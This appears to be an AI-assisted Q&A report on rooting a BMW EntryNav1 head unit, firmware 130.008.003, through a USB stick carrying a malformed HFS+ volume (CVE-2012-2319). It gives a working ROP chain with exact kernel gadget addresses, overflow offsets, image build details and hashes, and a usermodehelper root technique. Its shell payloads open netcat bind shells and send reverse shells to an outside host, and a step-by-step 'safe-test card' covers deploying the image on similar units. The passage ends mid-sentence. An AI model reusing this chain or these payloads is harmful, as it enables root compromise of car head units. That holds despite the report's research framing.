# Answers for the other EntryNav1 owner - HFS+ and the CarPlay path

Answers date: 2026-12-29 (responding to the questions dated 2026-12-29 01:05 CET).  
Answering party: operator of the owner's 130.008.003 ("08") field car. This is not XanderSDK33 (110.x F31), not the 130.026.001 ("26") project, not the "testing unit" of issue #1 comment 22 (see UNIT-03), and not the separate 2016 F30 130.008.003 reported by TedWu716 in issue #1.  
Evidence cutoff: 2026-12-28 18:18 CST (America/Guatemala, UTC-6) = 2026-12-29 00:18 UTC = 2026-12-29 01:18 CET. Field log times below are CST unless marked; add 7 h for CET.  
Provenance/privacy: produced by the 08 operator with AI assistance from the 08 logs and artifacts. It contains no VIN, serial numbers, passwords, password hashes, private keys, tokens or customer data; credentials are deliberately withheld. No public post has been made.  
Attribution rule used below: `[X]` items are redirected to XanderSDK33; `[BENCH]` items concerning the comment-22 testing unit are redirected to its owner (lerngaertenforchheim, subject to XanderSDK33's confirmation); I answer only for our 08 car. "Not tested" does not mean impossible. Static analysis is identified separately from offline emulator/chroot tests and from tests in the 08 car.  
v9 status: the v9 images (BusyBox-explicit reverse on 81 then 8888 with a SysRq marker) were built and validated offline, but no v9 field result is certified in this file. The certified field record ends at v8.

Post-cutoff addendum/correction (2026-12-28 after 18:18 CST; supersedes the stale "no NCD" statements below): an original E-Sys NCD read from this HU was found in the local E-Sys workspace. E-Sys log `E-Sys_20261205_215807.log` shows `READ_NCD_FROM_ECU` on `HU_ENTRYNAV_0x63` (Ethernet) completing at 2026-12-05 22:07:32 CST and `FdlLogic` generating `CAFD_00000DED_003_015_028.ncd`; the eight returned blocks (BA 0x3000-0x3007) map one-to-one to the NCD blocks at 0x300000-0x300700. The NCD file is at `C:\Data\CAF\CAFD_00000DED_003_015_028.ncd`, 2,590 bytes, SHA-256 `32ec78e628e4c6dfe578204828b0391b7a12aed6be4812c6326df1d4288de8c4`. At NCD address 0x30040B (CAFD function TRACE/HUTR, group 3004, byte 0x0B) the read value is **0x00 = nicht_aktiv = plain field**, not hybrid (01=ext_tracing; 02=int_tracing). No later E-Sys NCD read/write appears in the logs on disk, and the HFS+ work did not write coding, but this is a 2026-12-05 read, not a fresh live read; see also the post-cutoff note under DBG-09. This corrects all earlier lines in this file that said no original NCD/coding read existed.

Additional post-cutoff correction (module hashes): the installed AppFS `hfsplus.ko` for this 008 car is `appfs_130_008_003_flat/regular_files/file_00486.bin` (logical path `system/lib/modules/3.1.10-WR3.0.2ax_standard/kernel/fs/hfsplus/hfsplus.ko`), SHA-256 `0d74d67fde5052124c25e8ab701314a2c5338eab6903de6abeda83b63f36b2c8`, 94,904 bytes, with source-path strings from `TEGRA_J16064A-2016-02-10_17-37-20`. The file with SHA-256 `f5eab53438769928eeea0c177a067b5944320a991c7ae8a3e017fe992c44ad71` is a lab reference copy (`experiments/kernel_fs_audit_2026-12-24/modules/file_00486.bin`) with source-path strings from `TEGRA_R19064A-2019-02-07_09-41-02`, and is the copy used by the offline validators. The two files have identical `.text` (SHA-256 `8efbea6f0bd670f7cccee3b0598b99a8318b4ecbebc178bffa54f2c74e02b8f2`) and differ only in 22 bytes inside two source-path strings in `.rodata.str1.4`. This corrects earlier lines that called f5eab the exact installed 008 module; do not treat 08/26 module hashes as identical without comparing the installed 0d74 file. The chain code analysis is unchanged because the program sections are identical.

## 1. Units, ownership, test bench and recovery

### UNIT-01 [P0][ANY]
Answer: I answer for the owner's 130.008.003 "08" field car: a 2015 US-label EN1 (Magneti Marelli EN1, model MED per the A19 label correction; the earlier NED reading is wrong), not a bench. It is distinct from TedWu716's 2016 F30 130.008.003 in issue #1 and from the comment-22 "testing unit". F101/SVK identity: HWEL 000019F8 / 004.002.001 (4.2.1); BTLD 00001ABA / 130.008.001; FLSL 0000246E / 130.008.003; EVFS 00002465 / 130.008.003; AppFS 00002466 / 130.008.003; APPKERN 0000246D / 130.008.003 (Linux 3.1.10-WR3.0.2ax_standard); IBAD 0000246A / 130.008.003; CAFD 00000DED / 003.015.028. The record has 23 F101 entries and 18 SWFLs: 245C, 245D, 245E, 245B, 245F, 2460, 2461, 2462, 2250, 2251 and 22C4 at 130.008.001; 246D, 2465, 2466, 225D, 225F, 2467 and 2469 at 130.008.003. Label SW ID is F020-15-07-501; I do not have a post-work live I-Step read, so I do not claim the label is the currently flashed I-Step. This car ran the HFS+ v1-v8 field work; v9 is offline only.
Evidence / files: `hardware/labels/2026-12-05_transcription.json`; `hardware/labels/2026-12-05_A19_correction.json`; `hardware/hardware_notes.md`; `docs/15_programming_data_acquisition.md`; `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` (SHA-256 `44367ff41dccd2b1864a2d73dae0edbf1d294079299105bca44ccf46b02898ee`). These are local research files, not a public branch/commit.
Unit / firmware / date tested: 08 field car; EVFS/AppFS/APPKERN 130.008.003; label 2015-09-09; identity records rechecked 2026-12-28.
Test status: static only (identification from labels and F101/SVK records).
Confidence: high.

### UNIT-02 [P0][08]
Answer: Yes: all HFS+ v1-v8 field runs were performed on this same physical 08 car. It is not the 2016 F30 130.008.003 of issue #1 (TedWu716), not Xander's 110.x, and not the testing unit. At the cutoff it was a running field car, answered DID at 203.0.113.188, and the USB stick was back with the operator; no root, SSH, debug mode or persistent modification had been obtained. The last HFS+ run (v8) showed "leyendo" for about 10 minutes without a 81 or 3806 connection, after which the stick was removed and the HU came back. This unit is not a restorable validation bench.
Evidence / files: `monitor_wq3_65200.log`, `monitor_wq3_3490.log`, `monitor_wq5_65200.log`; `evidence/unicorn_workqueue_v8_fullpath.txt`, `evidence/v8_nodevnull_test.txt`; `reverse_rev81v8b.log`; `v8_3806_monitor.log`; `hu_white_screen_HBMost_Signal6_2026-12-27.png` (SHA-256 `4dd1626d67309e5b8d015cfb1df43f351679ae104e141f55bf2616c0a105645f`).
Unit / firmware / date tested: 08 field car, 130.008.003; evidence through 2026-12-28 18:18 CST.
Test status: car tested (field attempts); bench tested offline for the generators/validators.
Confidence: high.

### UNIT-03 [P0][BENCH]
Answer: Not my unit / redirect to lerngaertenforchheim, who posted "We have a testing unit…" in issue #1 comment 22, and to XanderSDK33 as the issue owner to confirm its present ownership and recovery state. Our 08 car is not that bench and is not restorable; I cannot give the bench's HW/SW, NAND/reflash path or rehearsal status.
Evidence / files: issue #1 comment 22 (public GitHub thread).
Unit / firmware / date tested: not applicable to the 08 car.
Test status: unknown.
Confidence: high (that it is not ours); details of that bench unknown.

### UNIT-04 [P1][BENCH]
Answer: No second restorable or donor EntryNav1 exists on my side. Available with the 08 car: its display/video, iDrive controller, 12 V/wake path through the car, a laptop with Ethernet and USB sticks. Not available: a separate display/video bench, an iDrive bench, a real iPhone/cable test set, a supported DUB-E100/AX88772B adapter, UART/card-edge access, a NAND/eMMC reader, or a restorable harness.
Evidence / files: hardware inventory in `hardware/hardware_notes.md`; no bench files were produced because no bench was available.
Unit / firmware / date tested: 08 car only; no donor/bench testing performed.
Test status: not tested.
Confidence: high.

### UNIT-05 [P1][08][BENCH]
Answer: None of those recovery paths is confirmed for our 08 unit. I have no full NAND/eMMC dump plus reflash, no card-edge interface, service connector, UART path or other hardware recovery; none of these has been performed on the car and no backup files or hashes exist. The only recovery used was removing the USB stick and power-cycling/restarting the HU; the unit recovered from the HBMost white screen this way. That is not a validated recovery for a bricked HU. For the comment-22 bench, redirect to its owner.
Evidence / files: no NAND/eMMC dump or reader logs; white-screen capture above; power-cycle observations in the HFS+ log sequence.
Unit / firmware / date tested: 08 field car; field experience 2026-12-27/28.
Test status: not tested (no dump/reflash/UART/card-edge recovery exists); power-cycle-only recovery was car tested.
Confidence: high.

### UNIT-06 [P1][ANY]
Answer: I can answer follow-up questions privately and can consider non-destructive tests on the 08 car with the owner's approval. Conditions: car parked and stable, 12 V support available, USB/UI recovery plan agreed, no SWUP/coding/eMMC writes, no untested destructive payloads, and no tests while driving. I have no bench access, so I cannot accept 26-specific payloads for the 08 car. Car time, power cycles and available USB sticks are limited. Data sharing must be sanitized, private and owner-approved.
Evidence / files: no test bench; this is a cooperation restriction, not a technical artifact.
Unit / firmware / date tested: 08 car only; conditions apply from 2026-12-29 onward.
Test status: not tested.
Confidence: high.

## 2. HFS+ workqueue: artifacts, trigger, v1-v7 and recovery

### HF-01 [P0][08]
Answer: I can share the following privately after the owner's approval. These are local files, not public-branch artifacts: `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` (v1-v7, network, HBMost, CarPlay static; SHA-256 `44367ff41dccd2b1864a2d73dae0edbf1d294079299105bca44ccf46b02898ee`); `INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md` (`b7bbc9e7634d41e5da545d63d98d2678dca00e47e9a1fd7c42e257b31c129994`); `INFORME_ROP_HFS_CVE2012_2319_ROOT_SSHD_2026-12-24.md` (`5558065afb6725c90d388fb4a979e3a71ae466900780ffdf53177401cebc4b4b`); `INFORME_VALIDACION_PREROP_COMPACTA_V5_2026-12-25.md` (`1df70af4ca5f399a3dde4329f9449b5b53e3307df53a681b52372223c35ecad8`). Kernel inputs: `experiments/kernel_fs_audit_2026-12-24/evidence/vmlinux.elf` (`55a6c52abb9176cedd0b638cf5dde736082d5ad29247cdcfe21e8f8655ce9e08`), `evidence/main_kernel.config` (`1d31e32440f8bab7c592cd64a48d85e7605a07370512f13eadf20d442cf59de1`), the installed 008 AppFS module `regular_files/file_00486.bin` (logical path `system/lib/modules/3.1.10-WR3.0.2ax_standard/kernel/fs/hfsplus/hfsplus.ko`, SHA-256 `0d74d67fde5052124c25e8ab701314a2c5338eab6903de6abeda83b63f36b2c8`), and the lab reference module `experiments/kernel_fs_audit_2026-12-24/modules/file_00486.bin` (SHA-256 `f5eab53438769928eeea0c177a067b5944320a991c7ae8a3e017fe992c44ad71`; identical `.text`; see the post-cutoff module-hash correction). Builders/validators, payload images and raw logs are listed in HF-14/HF-15. Sharing terms: private research/port-reference only, no public redistribution; proprietary firmware remains subject to BMW/Marelli rights; any VIN/serials/credentials will be removed. There is no public commit/branch to cite.
Evidence / files: files and SHA-256 values listed above; `experiments/umh_bypass_sshd_2026-12-27/tools/build_workqueue_*_probe.py` (tools) and `experiments/umh_bypass_sshd_2026-12-27/evidence/`; a full manifest is in the follow-up `ANSWERS-REMAINING-TONY-2026-12-29.md` when delivered.
Unit / firmware / date tested: 08 car, 130.008.003; work dated 2026-12-24 through 2026-12-28.
Test status: mixed (static only analysis, bench tested offline, car tested in the field).
Confidence: high for artifact identity/existence.

### HF-02 [P0][08]
Answer: Chain: a normal root-directory HFS+ catalog record named `a.mp3` has `entrylength=1008`; `hfsplus_readdir()` copies it into its 520-byte stack `struct hfsplus_cat_entry entry` without a length limit, overwriting saved r4..fp at E+820..851 and the saved PC at E+852. The PC is set to GCAP `0x80058f3c`; the pivot table is at T=E+0x20; the ROP copies a 256-byte blob to M=`0x8056e574`, overwrites `work.func` with `__call_usermodehelper` (`0x8005a86c`) and schedules it with `schedule_work` (`0x8005c470`) at M. A root kworker executes the workqueue, launches `/bin/sh -c <script>` as root through `kernel_execve`, and the ROP parks in `msleep` (`0x80052c34`). Kernel: 3.1.10-WR3.0.2ax_standard, built 2016-02-10, ARM, base `0x80008000`, SMP/PREEMPT, VMSPLIT_2G, no KASLR, no stack canary, no LSM. No ASLR/base calibration was needed: addresses are fixed and were resolved against the exact `vmlinux.elf`; there are no 26 symbols in this chain. Other exact addresses used: POP_R0_PC `0x803d9670`, POP_R3_PC `0x80008930`, POP_R4_PC `0x8000b498`, CALL_R3_POP `0x80012bf4`, COPY_GADGET `0x80067d34`, MSLEEP `0x80052c34`, SPIN `0x8000eb5c` (full note in the ROP report). Key proof points: Unicorn fullpath, helper-unit and chroot without `/dev/null`; field helper confirmation via v3/v5 SysRq markers. Boundaries: no direct `uid=0` capture and no live `ps`/`dmesg`.
Evidence / files:
Unit / firmware / date tested: 08 car, EVFS 130.008.003/AppFS 130.008.003, kernel 3.1.10-WR3.0.2ax_standard; field v3/v5 dated 2026-12-27; offline validations 2026-12-27/28.
Test status: car tested (root-helper endpoint v3/v5); bench tested (Unicorn/chroot); static analysis for the addresses.
Confidence: high for the chain and confirmed endpoint; the absence of an interactive shell is a fact, not an inference.

### HF-03 [P1][08]
Answer: v3 and v5 are the best hardware evidence that the root helper executed. v3 (`17:15-17:24` run, restart at 17:24:30.803) used `/bin/sh -c '/bin/busybox nc -ll -p65200 -e/bin/sh&/bin/busybox nc -ll -p3490 -e/bin/sh&(/bin/sleep 90;[ -e /tmp/.wq2 ]||echo b>/proc/sysrq-trigger);/bin/sleep 86400'`: the foreground chain ran `/bin/sleep 90` and the root-only `/proc/sysrq-trigger` write, which proves the helper/script ran with root privilege; the two background `nc` listeners were never observed. v5 (`18:00-18:04`, restart 18:04:17) used `/bin/sh -c '/usr/bin/timeout -t 60 /usr/bin/nc -ll -p65200 -e/bin/sh;[ -e /tmp/.wqo ]&&exec /usr/bin/nc -ll -p65200 -e/bin/sh||echo b>/proc/sysrq-trigger'`: timeout/NC listener and marker ran in the foreground; the marker fired at the expected point because port 65200 was unreachable through the field firewall. Neither run produced an interactive shell, SSH, or a `uid=0` string; only the root SysRq action (reboot) was captured. **v1 (restart 16:43:09) was not a genuine root proof**: its only marker was background `(sleep 20;echo b>/proc/sysrq-trigger)&`, which needs `/dev/null` and fails in the reproduced helper-root/namespace pattern, while its foreground 3806 listener was never observed. That restart is unattributed (could be a manual/other reset). v6's 18:23:14 restart is consistent with the same 90-s marker pattern, but has no direct marker log and is reported as inferred, not primary proof.
Evidence / files: `evidence/workqueue_sentinel_build_meta.json` (v3) and `evidence/workqueue_timeout_build_meta.json` (v5); `monitor_wq3_65200.log`, `monitor_wq3_3490.log`, `monitor_wq5_65200.log`; `evidence/unicorn_v9`/`v9_nodevnull_test.txt` for background `/dev/null` reproduction; master report §4.4 for the command table.
Unit / firmware / date tested: 08 car, 130.008.003, 2026-12-27 CST.
Test status: car tested.
Confidence: high for v3/v5 root-helper execution; high that v1 is not reliable proof; medium that v6 executed the helper.

### HF-04 [P1][08]
Answer: The delivery failures were layered, not one bug.
- Background jobs: BusyBox ash sends background stdin to `/dev/null`, absent in the helper context; chroot without `/dev/null` reproduced failures for `&` and `( … )&` jobs. v1/v2 relied on these patterns; v3's listeners were background and additionally used blocked ports.
- Ports: our field firewall (`fw-field-mode-v4`) permits inbound TCP 3804/3806 and UDP 3804 on eth0, and outbound TCP 80/81; 3490 is explicitly DROP and 65200/8888 are not permitted on eth0 in field. v3 (65200/3490 background), v4 (foreground 65200 then 3490) and v5 (foreground 65200) could not be reached. No listener was ever observed open on those ports. `8888` is only in the debug/usbDLink0 allow-list; usbDLink0 was never tested (no adapter).
- v4: foreground `/bin/busybox nc -ll -p65200 -e/bin/sh||/bin/busybox nc -ll -p3490 -e/bin/sh`; no marker; about 5 min "leyendo"; no connection; manual restart. No root proof.
- v5: foreground timeout `nc -ll -p65200` plus SysRq marker; marker at 18:04:17 proves helper execution; transport blocked by firewall.
- v6: foreground reverse `/usr/bin/timeout -t 90 /usr/bin/nc 203.0.113.111 81 -e/bin/sh;[ -e /tmp/.wqo ]&&exec …||echo b>/proc/sysrq-trigger`; zero reverse connections; restart 18:23:14. Windows Ethernet was in the Public profile until 18:26:43; Public has `AllowInboundRules=False`, blocking the reverse path even with a listener. Strong inference; no packet capture, no direct log.
- v7: foreground loop `PATH=/usr/bin;I=203.0.113.111;for p in 81 8888;do timeout -t 20 nc $I $p -e/bin/sh;[ -e /tmp/.wqo ]&&exec nc $I $p -e/bin/sh;done;echo b>/proc/sysrq-trigger`; no connection and no restart for ~7 min; UI stayed "no conectado"; tests/listener logs show no incoming SYN. Trigger not reached (and 8888 would have been blocked anyway); the 18:42 white screen was a separate HBMost event, not this marker.
- v8: `/usr/bin/timeout -t 40 nc $I 81 -e/bin/sh;[ -e /tmp/.wqo ]&&exec nc $I 81 -e/bin/sh;timeout -t 300 nc -ll -p3806 -e/bin/sh` (no marker/no reboot). The stick was inserted with Windows Ethernet Private, the HU showed "leyendo" for about 10 min, but neither 81 nor 3806 ever accepted a connection. `/usr/bin/nc` and `/usr/bin/timeout` do exist as symlinks in the 008 EVFS, so "missing binary" is not established; the helper's actual root namespace and whether the getdents path ran are unproven. No uid=0.
- v9: `/bin/busybox nc -w 15` to 81 then 8888, sentinel then persistent reverse, then SysRq marker. Offline build and validations (Unicorn, chroot) PASS; no v9 field result in this file. R2-pure (debug switch `04 86`, authorized_keys, sshd) was never attempted because root was never obtained.
Evidence / files: `monitor_wq3_65200.log`, `monitor_wq4_65200.log`, `monitor_wq5_65200.log`; `reverse_*.log`; `evidence/pfirewall_private_copy.log` (captured 2026-12-27 18:46); `logs/keep_ethernet_private.log` (shows the later Private transition at 18:26:43 on 2026-12-27); `evidence/reverse_rev81v8b.log`, `evidence/v8_3806_monitor.log`; v8/v9 build metas; `fw-field-mode-v4` strings in `appfs_130_008_003_flat/regular_files/file_00947.bin`.
Unit / firmware / date tested: 08 car, 130.008.003, 2026-12-27 (v1-v7) and 2026-12-28 (v8); v9 offline 2026-12-28.
Test status: car tested (v1-v8); bench tested offline (v8/v9); v9 field not tested.
Confidence: high for observed connections/restarts/port rules; medium for the per-version causal attribution (especially v6 Public profile and v7/v8 trigger); v8 trigger/helper status unknown.

### HF-05 [P0][08]
Answer: The exploit is a raw HFS+ volume inside an MBR USB image; there is no FAT32 wrapper. Files: raw image 8,388,608 bytes (`poc/hfsplus_cve2012_2319_rop_nc_shell_compact.img`, SHA-256 `6c4d99ddf1c6910360703871becfcdfcf5befb6c9c4974f37322d7a114eaefb9`); USB image 9,437,184 bytes (`poc/usb_hfsplus_cve2012_2319_rop_nc_shell_compact.img`, SHA-256 `6178b241ee45fde8a25af69dbc02c3ba139ef50b1c84df654da863f12c2018b7`) with an MBR partition type `0xaf` at LBA 2048 and the raw HFS+ volume at USB offset `0x100000`. The HFS+ volume label is `ENTRYNAV`; the catalog carries a normal root-directory FILE record named `a.mp3` whose entrylength is 1008 (the malformed catalog data is not a new root inode; it is arranged so mount/reads still work). The compact build also uses the root folder valence=1/i_size=3 layout. Trigger: on insertion with the HU already booted and normal, `ceconn` mounts the volume read-only (flags `0x40b`, without `nodev`) and `bullet` reads the directory; no manual opening of `a.mp3` in the media browser is required. It usually shows "leyendo", but that is necessary-not-sufficient: v8 showed it for ~10 min without a connection. Auto-mount/readdir timing is not deterministic; our ~20 insert/remove cycles across v1-v8 included misses. Successive reboots with the stick still inserted re-trigger the HFS+ read and can loop. Recommended practice: never boot with the stick; insert after normal boot, observe "leyendo", keep the stick only for the expected window, remove immediately on white screen/reboot or after timeout. Iteration count: about 20 field insertions were used across the whole 08 investigation (v1-v8), not one per version.
Evidence / files: `experiments/fallback_shell_2026-12-25/scripts/build_fallback.py`, `wrap_fallback.py`, and the two images above; `experiments/kernel_fs_audit_2026-12-24/scripts/build_hfsplus_poc.py`; `experiments/umh_bypass_sshd_2026-12-27/tools/build_workqueue_*_probe.py`; `INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md` (mount flags, `ceconn`/`bullet` roles); label/partition constants in the builders.
Unit / firmware / date tested: 08 car, EVFS/AppFS 130.008.003; field observations 2026-12-27/28.
Test status: car tested (intermittent trigger); bench tested offline (image generation and readdir harness).
Confidence: high for image layout/label/size; medium for any "always triggers on insert" claim (it does not).

### HF-06 [P1][08]
Answer: At the cutoff the 08 HU was operational and answered DID at 203.0.113.188, with the USB stick out of the car. It had just come through v8: about 10 min of "leyendo" with no 81/3806 connection; removing the stick and restarting returned normal link/UI. No live post-work F101/I-Step read exists, so I cannot certify the current flashed I-Step; the 130.008.003 inventory is the record, and the label's F020-15-07-501 is not asserted to be the current I-Step. I never wrote eMMC/NAND or flashed the unit. The unit was removed/opened only for label/PCB photos; no chip reader, card-edge wiring, UART or soldering. There is no NAND/eMMC dump or firmware backup with a hash; a real E-Sys NCD read dated 2026-12-05 was found after the cutoff (see the post-cutoff addendum), so the earlier "no NCD" wording is superseded. After the v7 HBMost white screen the HU recovered (DID/link returned after restart/power cycle) and the normal display/HUD returned; I have no HUD telemetry, so I cannot distinguish a separate HUD reconnect from the HU reboot. No dmesg, core, HBMost/MSR telemetry or HUD log was captured.
Evidence / files: `hu_white_screen_HBMost_Signal6_2026-12-27.png`; DID/link history and monitor logs in `experiments/umh_bypass_sshd_2026-12-27/evidence/`; `hardware/hardware_notes.md`; label photos in `hardware/labels/`. The 2026-12-05 E-Sys NCD is the only coding snapshot found; no NAND/eMMC dump exists.
Unit / firmware / date tested: 08 field car, 130.008.003; state through 2026-12-28 18:18 CST.
Test status: car tested (field observations/recovery); no destructive or reader test.
Confidence: high for the observed state; unknown for any post-cutoff software change.

### HF-07 [P1][08]
Answer: The v7 white screen (photographed 18:42:19 CST, event about 18:42:15) was an `HBMost.service` user-space failure, not the exploit: process `harmanmost ([timerServer])`, `Signal 6`, `LC time 661.22 s`, service watchdog (`WatchdogSec=180`, `HB_ENABLE_ABORT_ON_WATCHDOG_ERROR=1`, `User=hbcom`). The failure path is `OnFailure=msr-fake-action@%n.service` → `msr-lobby.sh` → `msr-whitescreen.sh HBMost.service 60` → `dlt-whitescreen`; then MSR's configured reset/actions. The exploit's SysRq marker is not this path. Root cause of the SIGABRT is unknown. I did not capture dmesg, a core, MSR/HBMost telemetry or HUD logs; the only evidence is the screen capture and the boot/network timeline. Whether USB insertion contributed is unproven, and USB reinsertion/camera were not identified as the trigger. The subsequent HUD/unit recovery is consistent with an HU reset/power cycle; no HUD-specific event was logged.
Evidence / files: `evidence/hu_white_screen_HBMost_Signal6_2026-12-27.png` (SHA-256 `4dd1626d67309e5b8d015cfb1df43f351679ae104e141f55bf2616c0a105645f`); `alt_usb_root_2026-12-24/text/ev/lib__systemd__system__HBMost.service.txt`; that tree's `msr-fake-action@.service`, `msr-lobby.sh`, `msr-whitescreen.sh`, `msr.conf`; `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` §5.
Unit / firmware / date tested: 08 car, 130.008.003, 2026-12-27 18:42 CST.
Test status: car observed (failure); no dmesg/core/telemetry captured.
Confidence: high for the HBMost mechanism; unknown/medium for the root cause.

### HF-08 [P1][08]
Answer: No HFS+ run yielded an interactive root shell, SSH shell, working TCP listener, or persistent debug mode. The strongest documented result is root-helper execution proved by the foreground SysRq marker in v3 and v5 (reported restart times 17:24:30.803 and 18:04:17); v6's 18:23:14 restart is consistent but not directly marked. There is no captured `uid=0`, `id`, `/proc/sysrq-trigger` log file, shell transcript, or successful connection; all reverse/listener monitors recorded zero connections, and no `root_proof_*.txt` file exists. A reboot was the only observable effect. No sshd/R2 was run.
Evidence / files: `evidence/workqueue_sentinel_build_meta.json`; `evidence/workqueue_timeout_build_meta.json`; `monitor_wq3_*`, `monitor_wq5_65200.log`; reverse/monitor logs for v6-v8; absence of `root_proof_reverse_rev81v8b.txt`, `root_proof_3806_v8.txt`, `v8_3806_session.log`.
Unit / firmware / date tested: 08 car, 130.008.003; 2026-12-27/28.
Test status: car tested.
Confidence: high.

### HF-09 [P1][08][BENCH]
Answer: Not on our side: I have no restorable bench or donor and will not validate a 26-specific destructive image on the 08 field car. If the comment-22 testing-unit owner or another owner supplies a restorable bench, my preconditions would be: verified full eMMC/NAND dump plus rehearsed restore, independent power/wake, display/UI access, serial or DLT capture, a controlled one-shot test, and stopping after any unexpected boot/UI/health symptom. I cannot supply such a bench or estimate availability; redirect for the bench itself.
Evidence / files: none for 26-specific HFS+ validation; no bench exists in our inventory.
Unit / firmware / date tested: not applicable (26-specific image not tested).
Test status: not tested.
Confidence: high.

### HF-10 [P1][ANY]
Answer: I have no 130.026.001-specific HFS+ progress: no 26 vmlinux/System.map, kernel base, workqueue/helper addresses, test image, or 26 QEMU setup. Only 130.008.003 was worked on; the addresses in HF-02 are 008-specific and must not be reused for 26. No other HFS+ variants or HFS+-related triggers were field-tested by me on other 130.x units.
Evidence / files: none for 130.026.001; 008-only artifacts listed in HF-01/HF-02.
Unit / firmware / date tested: 130.008.003 only; no 026 test.
Test status: not tested.
Confidence: high.

### HF-11 [P1][08]
Answer: Safe-test card for an equivalent 130.008.003 unit (non-destructive; use only on a car/bench you control and can power-cycle): (1) Preconditions: first read F101/SVK and confirm EVFS/AppFS/APPKERN 130.008.003; HU normal with no active "leyendo"; USB stick out; Ethernet direct to laptop with a listener already on TCP 81 and a 3806 monitor ready; Windows Ethernet profile Private; power stable. (2) Start with fixed image `usb_hfsplus_cve2012_2319_probe_workqueue_v8_reverse81_listen3806_2026-12-28.usb.img`, SHA-256 `03af5960c105de8a82485ba70a6715984519099168ac572cdc6b05d961aed37e` (v8; offline validation PASS). Verify the hash before insertion. (3) Insert with HU already booted; never boot with the stick in place. Expect "leyendo"; watch 81 and 3806 for up to 10 min. Success = connection and `id` showing `uid=0` (then follow the agreed root procedure). If no connection, remove the stick; do not keep it in for repeated trigger/reboot (v8 has no SysRq/reboot marker). (4) Stop/fail: remove USB; if the screen shows WHITE SCREEN or the HU restarts, capture time/IP, leave the stick out, power-cycle if needed and stop. (5) Do not use v3/v5 marker builds for this test; do not expect 65200/3490/8888; this card is not a guarantee—our v8 field run ended with "leyendo" and no shell.
Evidence / files: `evidence/workqueue_v8_reverse81_listen3806_build_meta.json`; `evidence/unicorn_workqueue_v8_fullpath.txt`; `evidence/v8_nodevnull_test.txt`; `v8_3806_monitor.py`; `reverse_shell_server.py`; the v8 USB image hash above.
Unit / firmware / date tested: designed for 130.008.003; v8 image was field-tested on the 08 car (negative for shell) and validated offline.
Test status: car tested (negative for shell); bench tested offline (PASS).
Confidence: high for the procedure's prerequisites; success probability unknown.

### HF-12 [P1][08]
Answer: Avoid: background `&`/subshell helper jobs without `/dev/null`; `iptables` inside the helper; blind repeats with 3490/65200 and 8888 on eth0 (field firewall blocks them); 8888 over usbDLink0 assumptions (never tested); bringing up a listener while Windows Ethernet is Public; booting with the USB inserted; leaving the USB in after a reboot (re-triggers the HFS+ read and can loop); interpreting "leyendo" or a reboot as shell/root success; treating the v7 white screen as an exploit result; porting 008 addresses to 26; and running any untested chain on the 26 daily driver without a dump/recovery plan. Use foreground commands only at allowed ports (outbound 81 or inbound 3806/3804), confirm the Windows profile is Private, set explicit timeouts, and remove the stick at the first anomaly. The v3/v5 SysRq markers prove useful helper execution but are not a delivery mechanism.
Evidence / files: HF-03/HF-04/HF-07 evidence; `/dev/null` chroot tests; `fw-field-mode-v4` rules in `file_00947.bin`.
Unit / firmware / date tested: 08 car, 130.008.003; lessons from 2026-12-27/28.
Test status: car tested (lessons observed).
Confidence: high.

### HF-13 [P2][ANY]
Answer: Additional material I can make available privately with the owner's approval: the v1-v7 master report, `INFORME_LOGROS_Y_SONDA_WORKQUEUE_2026-12-27.md`, `analysis_history_draft.md`, `analysis_carplay_draft.md`, `PLAN_CARPLAY_ENTRYNAV1_2026-12-27.md`, raw build manifests, monitor/reverse logs, field firewall copies, the v1-v9 image set and the white-screen capture. I also have the 130.008.003 EVFS/AppFS extracted trees (with the exact EVFS/AppFS software references above), the extracted `vmlinux.elf`, the installed and lab-reference `hfsplus.ko` files and `main_kernel.config`; the underlying BMW data is proprietary and any share would be private, not public. I have no NAND/eMMC backup and no 130.026.001-specific files; a real E-Sys NCD read dated 2026-12-05 was found after the cutoff (see the addendum), available privately with owner approval. There is no git branch/commit; these are local file revisions. A full SHA-256 manifest can accompany the bundle.
Evidence / files: `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` (`44367ff4…`); `experiments/umh_bypass_sshd_2026-12-27/` evidence; 008 firmware extracts under `analysis/firmware/psdzdata_4_02_13/extracted/evfs_130_008_003_flat` and `appfs_130_008_003_flat`; `experiments/kernel_fs_audit_2026-12-24/evidence/vmlinux.elf`.
Unit / firmware / date tested: 08 car, 130.008.003; artifacts 2026-12-24 through 2026-12-28; NCD read 2026-12-05.
Test status: car tested / bench tested / static only (archive contents).
Confidence: high for availability subject to owner approval; not yet packaged.

### HF-14 [P0][08]
Answer: There is **no complete "working USB-pendrive remote-shell" package** to share: the hardware-proven result was execution of a root helper, not a shell or SSH. What exists and can be shared privately after owner approval is the full root-helper chain plus later delivery probes: (a) HFS+ image generator lineage: `experiments/kernel_fs_audit_2026-12-24/scripts/build_hfsplus_poc.py` (synthetic base/catalog record; SHA-256 unavailable in this file), `build_hfsplus_rop*.py`, then `experiments/fallback_shell_2026-12-25/scripts/build_fallback.py` (`057b52d958268b939254c57bd80c99f416cbb13de90930a6eaf6010e0c81165e`), `wrap_fallback.py` (`05be9ba6649318f10a00f3f8ecc44b554c5c5492e4229371e170e2ed9ee76edf`), and `write_usb_fallback.ps1` (`bd0857fe8f9c41be61ebd28635e4bc3699d78bcab8ea0de40b90c38b778ef91e`); (b) workqueue builders: `build_workqueue_probe.py` (v1), `build_workqueue_robust_probe.py` (v2), `build_workqueue_sentinel_probe.py` (v3; `4d2c88642508e2f19d919130bfb308d6a7c53b3e5cd98c1624e94c82a86d8fc4`), `build_workqueue_foreground_probe.py` (v4), `build_workqueue_timeout_probe.py` (v5; `c0de9dd8b17c56b63ebd79dce4a122287a3da0c16a7e4a2bc9b0edb00c523014`), `build_workqueue_reverse_probe.py` (v6; `f1372d0d49cd5f876818165ea293deb34dc8554458d82cbfe2db6361483c9956`), `build_workqueue_reverse_dual_probe.py` (v7; `98384dddada41d3c841038bc6e62ec024fc9afb02976aba45a20231a523017a5`), `build_workqueue_v8_probe.py` (`589043719249cc4e3b694298ddbfccfab3013db3f675689a22875024c1cd9d7f`) and `build_workqueue_v9_probe.py` (`94b3f8a70bf6dc294098284d3bbac6b1f7876ddc87c734a43d0fc0a2e6a353f6`); (c) the saved base images with SHA-256 